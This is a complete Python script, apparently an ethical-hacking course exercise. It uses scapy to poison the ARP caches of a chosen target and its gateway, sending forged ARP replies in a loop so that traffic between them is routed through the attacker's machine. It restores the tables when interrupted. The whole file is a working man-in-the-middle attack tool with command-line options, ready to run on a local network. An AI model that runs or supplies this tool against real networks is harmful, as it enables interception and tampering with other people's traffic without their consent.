#!/usr/bin/env python

import scapy.all as scapy
import time
import sys
import logging
import optparse


def get_arguments():
    parser = optparse.OptionParser()
    parser.add_option("-t", "--target", dest="target_ip", help="IP address of target")
    parser.add_option("-g", "--gateway", dest="gateway_ip", help="IP address of gateway")
    (options, arguments) = parser.parse_args()
    if not options.target_ip:
        parser.error("[-] Please specify a target IP, use --help for more info")
    elif not options.gateway_ip:
        parser.error("[-] Please specify a gateway IP, use --help for more info")
    return options


def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0]

    return answered_list[0][1].hwsrc


def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.send(packet, verbose=False)


def restore(dest_ip, src_ip):
    dest_mac = get_mac(dest_ip)
    src_mac = get_mac(src_ip)
    packet = scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=src_ip, hwsrc=src_mac)
    scapy.send(packet, count=4, verbose=False)


logging.getLogger("scapy.runtime").setLevel(40)

options = get_arguments()

try:
    sent_packets_count = 0
    while True:
        spoof(options.target_ip, options.gateway_ip)
        spoof(options.gateway_ip, options.target_ip)
        sent_packets_count += 2
        print("\r[+] Packets sent: " + str(sent_packets_count), end=""),
        # sys.stdout.flush()
        time.sleep(2)
except KeyboardInterrupt:
    print("\n[-] Detected CTRL + C ..... Resetting ARP tables .....")
    restore(options.target_ip, options.gateway_ip)
    restore(options.gateway_ip, options.target_ip)
